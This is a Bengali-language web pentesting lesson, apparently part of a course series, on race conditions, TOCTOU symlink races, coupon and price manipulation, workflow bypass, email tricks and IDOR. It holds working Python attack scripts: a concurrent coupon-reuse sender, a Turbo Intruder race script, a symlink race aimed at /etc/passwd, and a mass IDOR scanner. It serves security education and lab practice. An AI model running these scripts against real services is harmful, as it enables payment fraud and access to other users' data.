# ক্লাস ১৫: Race Conditions ও Business Logic Vulnerabilities ⚡

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** HTTP, Web testing, Concurrency basics

---

## 🎯 এই ক্লাসে যা শিখবেন

- Race Condition — HTTP request timing attack
- TOCTOU (Time Of Check Time Of Use)
- Business Logic Bypass — কুপন, ডিসকাউন্ট, পেমেন্ট
- Workflow bypass ও state machine attacks
- Price and quantity manipulation
- Feature flags ও hidden functionality

---

## ১. Race Condition কী?

```
Race Condition = দুটো concurrent operation এর মধ্যে TOCTOU gap exploit

উদাহরণ:
1. আপনার account এ $100 আছে
2. দুটো $100 withdrawal request একসাথে পাঠান
3. Server: Check balance → $100 ok → deduct → $0
   Server: Check balance → $100 ok (একই time!) → deduct → -$100!
4. মোট $200 পেলেন $100 থেকে!

Real-world cases:
├── Coupon code use একাধিকবার
├── Gift card ব্যালেন্স negative করা
├── Referral bonus duplicate করা
├── Vote manipulation
└── File upload race (symlink attack)
```

---

## ২. HTTP Race Condition Testing

```python
#!/usr/bin/env python3
# race_condition.py — parallel request sender
import requests, threading, time
from concurrent.futures import ThreadPoolExecutor, as_completed

SESSION = requests.Session()
SESSION.headers.update({"Cookie": "session=your_token"})

def use_coupon(coupon_code):
    """একটি coupon code use করার attempt"""
    r = SESSION.post("https://target.com/apply-coupon", data={
        "code": coupon_code,
        "cart_id": "12345"
    })
    return r.status_code, r.json().get("discount", 0)

# Race condition: একই coupon 50x একসাথে পাঠান
COUPON = "SAVE50"
NUM_THREADS = 50

print(f"[*] Sending {NUM_THREADS} concurrent requests...")

results = []
with ThreadPoolExecutor(max_workers=NUM_THREADS) as executor:
    futures = [executor.submit(use_coupon, COUPON) for _ in range(NUM_THREADS)]
    for f in as_completed(futures):
        status, discount = f.result()
        if discount > 0:
            results.append((status, discount))
            print(f"[+] Got discount: {discount}%")

print(f"\n[+] Total successful: {len(results)} times!")
```

### Burp Suite Turbo Intruder দিয়ে Race

```python
# Burp Suite → Turbo Intruder Extension
# এটি HTTP/2 Single Packet Attack ব্যবহার করে (সবচেয়ে accurate!)

# single-packet-attack.py (Turbo Intruder script):
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=20,   # single packet এ 20 request!
        pipeline=False
    )

    for i in range(20):
        engine.queue(target.req, gate='race1')

    engine.openGate('race1')  # সব একসাথে fire!
    engine.complete(timeout=60)

def handleResponse(req, interesting):
    if req.status == 200:
        table.add(req)
```

---

## ৩. TOCTOU — File Upload Race

```python
# Scenario: File upload → virus scan → যদি clean → move to public dir
# Attack: symlink race condition

import os, threading, time, requests

def upload_file(filename):
    with open(filename, 'rb') as f:
        requests.post("https://target.com/upload", files={"file": f})

def symlink_race(public_dir, target_file):
    """যখন file public dir এ আসবে, সাথে সাথে symlink তৈরি করুন"""
    upload_name = "payload.jpg"
    public_path = f"{public_dir}/{upload_name}"

    while True:
        # Symlink: upload path → /etc/passwd
        try:
            if os.path.exists(public_path):
                os.remove(public_path)
                os.symlink(target_file, public_path)  # Race!
                time.sleep(0.001)
        except: pass

# Thread 1: file upload করুন
t1 = threading.Thread(target=upload_file, args=("benign.jpg",))
# Thread 2: symlink race করুন
t2 = threading.Thread(target=symlink_race,
                       args=("/var/www/uploads", "/etc/passwd"))
t1.start(); t2.start()
```

---

## ৪. Business Logic — Coupon ও ডিসকাউন্ট Abuse

```python
# Business Logic Bypass Checklist:

# ─── 1. Negative Quantity ──────────────────────────────────
requests.post("/cart/add", json={
    "product_id": 1,
    "quantity": -10  # negative quantity → negative price!
})

# ─── 2. Price Manipulation ────────────────────────────────
# Intercept checkout request → price parameter বদলান
requests.post("/checkout", json={
    "items": [{"id": 1, "quantity": 1, "price": 0.01}]  # $1000 item → $0.01!
})

# ─── 3. Coupon Stacking ────────────────────────────────────
# Race condition দিয়ে একই coupon multiple use করুন
# অথবা multiple discount stack করুন যদি check না থাকে:
for coupon in ["SAVE10", "SAVE20", "SAVE30", "FREESHIP"]:
    requests.post("/apply-coupon", json={"code": coupon})

# ─── 4. Gift Card Negative Balance ──────────────────────────
# R১০০ গিফট কার্ড দিয়ে R১৫০ কিনুন (যদি server check না করে):
requests.post("/pay", json={
    "gift_card": "CARD123",
    "amount": 150  # কার্ডে মাত্র ১০০ আছে
})

# ─── 5. Referral Self-Referral ────────────────────────────
# নিজের referral link নিজেই use করুন → infinite referral bonus
own_referral = "https://app.com/signup?ref=YOUR_ID"
# Different accounts বা cookies তৈরি করে
```

---

## ৫. Workflow Bypass — Steps Skip করা

```python
# Multi-step workflow এর মাঝের step bypass করুন

# উদাহরণ: Payment workflow
# Step 1: Cart → Step 2: Shipping → Step 3: Payment → Step 4: Confirm

# Attack: Step 3 (Payment) skip করে সরাসরি Step 4 তে যান
requests.get("/checkout/confirm?order_id=12345")
# Server step 3 complete হয়েছে কি check করে না!

# Password Reset Workflow Bypass:
# Step 1: Enter email → Step 2: Enter OTP → Step 3: New password

# Attack: Step 1 এ victim email দিন ও token পান
# তারপর Step 3 এ সরাসরি আপনার নিজের reset token দিন
# অথবা: reset token অনুমান করুন (sequential IDs!)

# State Machine Attack:
# Status: pending → approved → shipped → delivered
# Attack: shipped state তে refund request করুন (already shipped মানে real payment তো হয়নি?)
requests.post("/refund", json={
    "order_id": 123,
    "status": "shipped"  # status manually set করুন
})
```

---

## ৬. Email Address Manipulation

```python
# Email case sensitivity ও Unicode trick:

# ─── Case Insensitive Bypass ──────────────────────────────
# Register করুন: Admin@company.com
# → server lowercase করে: admin@company.com → already exists!
# কিছু server lowercase করে না:
register("ADMIN@COMPANY.COM")  # success!

# ─── Subdomain / Plus Address Trick ──────────────────────
# victim@gmail.com = victim+hack@gmail.com (Gmail!)
# সার্ভার যদি different account ভাবে:
register("victim+hack@gmail.com")
# → email আসে victim@gmail.com এ, কিন্তু new account!

# ─── Unicode / IDN Homograph ──────────────────────────────
# Real: alice@company.com
# Fake (VisuallyIdentical): alice@cοmpany.com (Greek ο)
register("admin@аpple.com")  # Cyrillic 'а' → different domain
```

---

## ৭. Insecure Direct Object Reference (IDOR)

```python
# IDOR = Object ID পরিবর্তন করে অন্যের data access

# Common IDOR locations:
# - GET /api/users/{id}        → আপনার id থেকে অন্যের id
# - GET /invoice/{id}.pdf      → অন্যের invoice
# - GET /messages?thread_id=N  → private messages
# - POST /admin/delete?id=N    → যেকোনো resource delete

# ─── IDOR via Encoded IDs ────────────────────────────────
# Sometimes IDs are base64/GUID:
import base64, uuid

# Base64 decode করুন:
encoded = "dXNlcl8xMDU="  # ← suspicious parameter value
decoded = base64.b64decode(encoded).decode()  # "user_105"
# → encoded "user_106" বানান: base64.b64encode(b"user_106")

# GUID?  UUIDs এ pattern আছে কখনো:
# Sequential: 00000000-0000-0000-0000-000000000001 → next user!

# ─── Mass IDOR Scan ──────────────────────────────────────
import concurrent.futures, requests

def check_idor(doc_id, session_token):
    r = requests.get(f"https://target.com/docs/{doc_id}",
                     headers={"Authorization": f"Bearer {session_token}"})
    if r.status_code == 200 and "your_username" not in r.text:
        return doc_id, r.text[:50]  # another user's document!

with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
    futures = {ex.submit(check_idor, i, "your_token"): i for i in range(1, 1000)}
    for f in concurrent.futures.as_completed(futures):
        result = f.result()
        if result:
            print(f"[+] IDOR found! doc_id={result[0]}: {result[1]}")
```

---

## ৮. Price Logic Bypass — Real Bug Examples

```
Real Bug Bounty Reports:

HackerOne #1185053 — Shopify: Race condition in discount application
→ 50% discount apply multiple times simultaneously
→ $500 bounty

HackerOne #761304 — Venmo: Race condition in money transfer
→ Double spend via concurrent transactions
→ $5,000 bounty

HackerOne #738553 — Grab: Refund race condition
→ Request refund for delivered order multiple times
→ $3,000 bounty

Approach:
1. Business logic সবসময় পড়ুন (ব্যবহারের নিয়ম)
2. "এটা করলে কি হয়?" — non-obvious flow চেক করুন
3. Negative/হাস্যকর values দিন
4. Concurrent requests পাঠান
5. State sequence ভাঙুন
```

---

## ✅ চেকলিস্ট

- [ ] Race condition exploit করেছি (ThreadPoolExecutor)
- [ ] Burp Turbo Intruder দিয়ে race করেছি
- [ ] Negative quantity attack বুঝি
- [ ] Coupon duplicate করেছি (lab)
- [ ] Workflow step bypass করেছি
- [ ] IDOR mass scan করেছি
- [ ] PortSwigger Race Condition labs করেছি
- [ ] Business logic lab (DVWA, bWAPP) করেছি

---

[⬅️ Class 14: Advanced SQLi](class-14.md) | [🏠 হোম](README.md) | [➡️ Class 16: AWS Pentesting](class-16.md)
